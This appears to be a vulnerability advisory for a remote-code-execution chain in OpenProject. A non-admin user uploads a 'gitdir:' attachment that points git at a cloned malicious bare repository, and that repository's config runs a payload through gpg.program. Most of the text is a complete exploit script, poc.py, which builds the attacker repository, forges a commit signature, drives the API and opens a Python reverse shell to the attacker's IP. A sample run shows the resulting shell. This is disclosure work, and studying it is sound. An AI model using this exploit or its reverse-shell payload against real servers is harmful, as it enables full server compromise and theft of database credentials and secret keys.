#  RCE via a Git "gitfile" Attachment used as a Local Repository Path 

- Published: 22.12.2026 (Reported: 18.12.2026)
- Severity: Critical (9.1) - `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H`
- Software: [OpenProject](https://github.com/opf/openproject)
- Version: `<=18.0.2`
- References:
- - CVE: TBA
- - [GHSA-7wvp-cx57-29xp](https://github.com/opf/openproject/security/advisories/GHSA-7wvp-cx57-29xp)

## Summary

A non-administrative user who may create projects can achieve remote code execution on the OpenProject server.

OpenProject validates a local Git repository path only by its *string*: the path must not start with an OpenProject-managed repository root. Git however, also accepts a plain file containing `gitdir: <path>` in place of a real `.git` directory and follows that pointer. The attachment storage directory is not on the list of forbidden roots. 

An attacker therefore:
1. lets OpenProject clone an attacker-controlled Git repository (with a working tree) that contains a second, malicious bare repository `evil/` as ordinary files
2. uploads a one-line attachment `gitdir: /app/repositories/<src>/evil`
3. registers that attachments storage path as the local repository of a second project

The next time anyone opens that repository page, `git log` follows the gitfile into `evil/`, loads its attacker-written `config` and executes an attacker-supplied program (`gpg.program`, triggered by `log.showSignature = true` and a signed commit).

The whole chain is reachable by a user holding only the `manage_repository` permission or the global **Create project** permission, since the creator of a project automatically becomes its administrator. Uploading the attachment works for any logged-in user.

## Details

**1. The path check only looks at the string.** OpenProject rejects a local repository path only if it starts with a managed repository root. It never checks what the path *is* on disk, so a plain file passes.

```ruby
# lib/open_project/scm/local_path_validator.rb:85
def forbidden_roots
  roots = [OpenProject::Configuration.scm_local_checkout_path,  # /app/repositories
           Repository::Git.managed_root,
           Repository::Subversion.managed_root]
  # ...
end

# app/models/repository/git.rb:194  (validity_of_local_url)
errors.add :url, :must_not_point_to_openproject_directory   # only blocks the roots above
```

An attachment path like `/var/openproject/assets/files/attachment/file/<id>/gitfile.txt` is not under any of those roots, so it is accepted.

**2. Cloning a remote repo drops attacker files on disk.** A remote `http(s)`/`git`/`file` URL is cloned **with a working tree** into `/app/repositories/<identifier>`, so every tracked file lands on disk unchanged, including an executable (git keeps mode `100755`) and a whole bare repository `evil/` stored as ordinary files.

```ruby
# lib/open_project/scm/adapters/git.rb:119  (checkout_repository!)
capture_out(["clone", checkout_uri, checkout_path.to_s], ...)   # clone WITH working tree
```

**3. Viewing the repo runs a program from its config.** Opening the repository page runs a plain `git log` (The function `lastrev` in `adapters/git.rb:287`, built into `git --git-dir <gitfile> log` at `:591`). The gitfile redirects `--git-dir` into `evil/`, whose attacker-written `config` sets `log.showSignature = true` and `gpg.program`. To verify the "signed" commit, git executes `gpg.program`:

```ini
# evil/config
[log]
	showSignature = true
[gpg]
	program = /app/repositories/<src>/payload.sh
```

Everything the attacker needs is an ordinary Git repository served over plain HTTP, the payload travels as *tracked files*, so no server-side hooks or Git access are required. Two files matter:
- `payload.sh` - must be committed with the executable bit (`100755`), which Git preserves on checkout. This runs the attackers command.
- `evil/` - a **bare** repository checked in as ordinary files (`evil/HEAD`, `evil/config`, `evil/objects/...`). Its `config` is the one shown above (`log.showSignature = true`, `gpg.program = .../payload.sh`), and it holds a single commit that *looks* signed.

Git treats a commit as signed if it simply carries a `gpgsig` header. Nothing is verified before `gpg.program` is invoked. The attacker can forge one without any key by adding a dummy signature block into a commit object and re-hashing it, then pointing the `evil/` branch at the result:

```
tree 4b825dc642cb6eb9a060e54bf8d69288fbee4904
author x <x@x> 0 +0000
committer x <x@x> 0 +0000
gpgsig -----BEGIN PGP SIGNATURE-----      <- dummy block, never validated
 
 AAAA
 -----END PGP SIGNATURE-----

x
```

`evil/` and `payload.sh` are then committed into an outer working-tree repo and exposed as a dumb HTTP remote (`git clone --bare ... && git update-server-info`). (The `poc.py` below automates all of this in `build_repo()`).

**The attack chain**, as a user with `manage_repository` (default Project admin) or the global `Create project` permission:

1. **Clone the attacker repo into a project.** `POST /api/v3/projects` creates a project `<src>` and two further requests enable the `repository` module and register a Git repository of vendor `git` (type **local**), whose URL is the remote `http://<attacker-host>/x.git`. Because the URL carries an `http` scheme, the first `GET /projects/<src>/repository` performs a checkout, using `git clone` **with a working tree**, into `/app/repositories/<src>/`:
   ```
   /app/repositories/<src>/payload.sh      # executable (100755)
   /app/repositories/<src>/evil/           # bare repo as plain files: HEAD, config, objects/
   ```
2. **Upload the gitfile as an attachment.** `POST /api/v3/attachments` with the one-line body `gitdir: /app/repositories/<src>/evil` (any logged-in user can upload this). The JSON response returns the attachment `id`. The file is stored at the predictable path `/var/openproject/assets/files/attachment/file/<id>/gitfile.txt`.
3. **Register that path as a second projects local repository.** Create project `<dst>`, enable the `repository` module and register a repository of vendor `git` (type **local**), with the URL `/var/openproject/assets/files/attachment/file/<id>/gitfile.txt`. The path check above only forbids the managed roots, so the attachment path is accepted, OpenProject replies *"The repository has been registered."*
4. **Trigger execution.** `GET /projects/<dst>/repository` renders the repository browser, which runs `git log` against the registered path. Git reads the file, follows `gitdir: .../evil`, loads `evil/config`, sees `log.showSignature = true` and to verify the forged commit executes `gpg.program = /app/repositories/<src>/payload.sh` as arbitrary code on the OpenProject server. (The `poc.py` catches an interactive reverse shell here.)

Registering `/app/repositories/<src>/evil` directly is rejected ("URL must not point to an OpenProject-managed repository directory"). Only the indirection through the gitfile attachment bypasses the check.

## Proof of concept

The full-chain exploit [`poc.py`](./poc.py) builds the attackers Git repository, serves it over HTTP, drives OpenProject through the four steps above and catches an interactive reverse shell from the server.

<details>
<summary><code>poc.py</code> - full chain exploit</summary>

```python
#!/usr/bin/env python3
import argparse, http.server, os, re, secrets, select, shutil, socket, subprocess, sys, tempfile, termios, threading, tty
import requests, urllib3
urllib3.disable_warnings()


def git(*args, stdin=None):
    return subprocess.run(["git", *args], input=stdin, capture_output=True, check=True).stdout


def build_repo(payload_path, payload):
    git("init", "-q", "--bare", "evil")
    tree = git("--git-dir", "evil", "hash-object", "-w", "-t", "tree", os.devnull).strip()
    commit = git("--git-dir", "evil", "commit-tree", "-m", "x", tree).strip()
    sig = b"\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n AAAA\n -----END PGP SIGNATURE-----\n\n"
    body = git("--git-dir", "evil", "cat-file", "commit", commit).replace(b"\n\n", sig, 1)
    signed = git("--git-dir", "evil", "hash-object", "-w", "-t", "commit", "--stdin", stdin=body).strip()
    git("--git-dir", "evil", "branch", "-f", "master", signed.decode())
    with open("evil/config", "a") as f:
        f.write(f"[log]\n\tshowSignature = true\n[gpg]\n\tprogram = {payload_path}\n")

    os.mkdir("work")
    shutil.move("evil", "work/evil")
    with open("work/payload.sh", "w") as f:
        f.write(payload)
    os.chmod("work/payload.sh", 0o755)
    git("-C", "work", "-c", "init.defaultBranch=master", "init", "-q")
    git("-C", "work", "add", "-A")
    git("-C", "work", "-c", "user.name=x", "-c", "user.email=x@x", "-c", "commit.gpgsign=false",
        "commit", "--allow-empty-message", "-qm", "")
    git("clone", "-q", "--bare", "work", "x.git")
    git("-C", "x.git", "update-server-info")


def serve(ip, port):
    httpd = http.server.HTTPServer((ip, port), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()


class OpenProject:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers["Sec-Fetch-Site"] = "same-origin"

    def get(self, path):
        return self.s.get(self.base + path)

    def post(self, path, **kwargs):
        return self.s.post(self.base + path, **kwargs)

    def token(self, path, action):
        html = self.get(path).text
        start = html.index(f'action="{action}"')
        return re.search(r'name="authenticity_token" value="([^"]+)"', html[start:start + 6000]).group(1)

    def login(self, user, password):
        token = self.token("/login", "/login")
        self.post("/login", data={"authenticity_token": token, "username": user, "password": password})

    def add_project(self, ident, repo_url):
        self.post("/api/v3/projects", json={"name": ident, "identifier": ident})
        modules = f"/projects/{ident}/settings/modules"
        self.post(modules, data=[
            ("authenticity_token", self.token(modules, modules)),
            ("_method", "patch"),
            ("project[enabled_module_names][]", "work_package_tracking"),
            ("project[enabled_module_names][]", "repository")])
        self.post(f"/projects/{ident}/repository", data={
            "authenticity_token": self.token(f"/projects/{ident}/settings/repository", f"/projects/{ident}/repository"),
            "scm_vendor": "git", "scm_type": "local", "repository[url]": repo_url})

    def upload_gitfile(self, target):
        resp = self.post("/api/v3/attachments", data={"metadata": '{"fileName":"gitfile.txt"}'},
                         files={"file": ("gitfile.txt", f"gitdir: {target}\n", "text/plain")})
        return resp.json()["id"]


def reverse_shell(ip, port, trigger):
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((ip, port))
    listener.listen(1)
    print(f"[*] waiting for shell on {ip}:{port} ...")
    threading.Thread(target=trigger, daemon=True).start()

    conn, addr = listener.accept()
    print(f"[+] shell from {addr[0]}")
    raw = termios.tcgetattr(sys.stdin) if sys.stdin.isatty() else None
    if raw:
        tty.setraw(sys.stdin)
    try:
        while True:
            readable, _, _ = select.select([sys.stdin, conn], [], [])
            if sys.stdin in readable:
                conn.send(os.read(sys.stdin.fileno(), 1024))
            if conn in readable:
                data = conn.recv(4096)
                if not data:
                    break
                os.write(sys.stdout.fileno(), data)
    finally:
        if raw:
            termios.tcsetattr(sys.stdin, termios.TCSADRAIN, raw)


def parse_args():
    p = argparse.ArgumentParser()
    p.add_argument("-b", "--url", required=True)
    p.add_argument("-u", "--user", required=True)
    p.add_argument("-p", "--password", required=True)
    p.add_argument("-a", "--attacker-ip", required=True)
    p.add_argument("-w", "--http-port", type=int, default=18000)
    p.add_argument("-r", "--rev-port", type=int, default=1337)
    p.add_argument("-s", "--src", default="rce-src")
    p.add_argument("-d", "--dst", default="rce-dst")
    p.add_argument("--checkout-root", default="/app/repositories")
    p.add_argument("--attach-root", default="/var/openproject/assets/files/attachment/file")
    return p.parse_args()


def main():
    o = parse_args()
    suffix = secrets.token_hex(3)
    o.src, o.dst = f"{o.src}-{suffix}", f"{o.dst}-{suffix}"
    payload = ("#!/bin/sh\nrm -- \"$0\"\npython3 -c 'import socket,os,pty;s=socket.socket();"
               f's.connect(("{o.attacker_ip}",{o.rev_port}));'
               "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")' &\nexit 1\n")

    workdir = tempfile.mkdtemp(prefix="op-rce-")
    os.chdir(workdir)
    build_repo(f"{o.checkout_root}/{o.src}/payload.sh", payload)
    serve(o.attacker_ip, o.http_port)
    print(f"[*] serving attacker repo on {o.attacker_ip}:{o.http_port}")

    op = OpenProject(o.url)
    op.login(o.user, o.password)
    print(f"[+] logged in as {o.user}")

    op.add_project(o.src, f"http://{o.attacker_ip}:{o.http_port}/x.git")
    op.get(f"/projects/{o.src}/repository")
    print(f"[+] cloned attacker repo into {o.checkout_root}/{o.src}/")

    aid = op.upload_gitfile(f"{o.checkout_root}/{o.src}/evil")
    op.add_project(o.dst, f"{o.attach_root}/{aid}/gitfile.txt")
    print(f"[+] attachment {aid} registered as local repo of {o.dst}")

    reverse_shell(o.attacker_ip, o.rev_port, lambda: op.get(f"/projects/{o.dst}/repository"))


if __name__ == "__main__":
    main()
```

</details>

Run it as a low-privileged user that may create projects:
```shell
python3 poc.py -b https://openproject.example.com -u attacker -p 'password' -a 192.168.1.120
[*] serving attacker repo on 192.168.1.120:18000
[+] logged in as attacker
[+] cloned attacker repo into /app/repositories/rce-src-9f3a1c/
[+] attachment 19 registered as local repo of rce-dst-9f3a1c
[*] waiting for shell on 192.168.1.120:1337 ...
[+] shell from 172.20.0.2
app@7f9c258ed0d4$ id
uid=1000(app) gid=1000(app) groups=1000(app)
```

**Paths:** the defaults (`--checkout-root /app/repositories`, `--attach-root /var/openproject/assets/files/attachment/file`) are for the Docker image. For a packaged installation, adjust them to that installs checkout and attachment storage paths.

**Preconditions:** the Git SCM is enabled (default: `enabled_scm = subversion, git`), attachments are stored on the local disk (Docker/package default) and the server can reach a Git host the attacker controls. OpenProjects SSRF policy blocks private IPs, so in practice the attacker can use any public Git host.

## Impact

A low-privileged user can execute arbitrary commands on the server as the OpenProject application user. 

This exposes:
- the database credentials (`DATABASE_URL`),
- `SECRET_KEY_BASE`, which allows forging sessions for any user, including administrators
- all attachments and repositories
- a pivot into the internal network

This is a full compromise of the OpenProject instance from a non-administrative account.

## Credits
Discovered and reported by Jonas Ampferl of [Hacking Cult GmbH](https://hackingcult.de/).
